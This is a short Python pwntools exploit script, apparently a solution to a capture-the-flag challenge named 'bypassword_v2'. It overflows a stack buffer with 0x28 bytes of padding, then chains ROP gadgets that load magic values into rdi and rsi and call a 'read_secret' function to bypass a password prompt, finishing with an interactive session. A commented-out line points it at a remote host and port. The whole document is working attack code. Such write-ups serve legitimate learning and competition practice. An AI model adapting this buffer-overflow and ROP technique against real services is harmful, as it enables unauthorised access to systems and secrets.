from pwn import *

context.log_level = 'debug'

HOST, PORT = "94.237.55.43", 43107
elf = ELF("/home/pyload/ctf/tokio/pwn/bypassword/bypassword_v2", checksec=False)
p = process("/home/pyload/ctf/tokio/pwn/bypassword/bypassword_v2")

# p = remote(HOST, PORT)


pop_rdi = 0x4017db
pop_rsi = 0x4017dd
read_secret = elf.symbols['read_secret']

payload = b"A"*0x28
payload += p64(pop_rdi); payload += p64(0xdeadbeef)
payload += p64(pop_rsi); payload += p64(0x1337c0de)
payload += p64(read_secret)

# Go through the menu until it asks for the password
p.recvuntil(b">> ")
p.sendline(b"2")

# Wait until password is asked
p.recvuntil(b"password: ")
p.sendline(payload)
p.interactive()
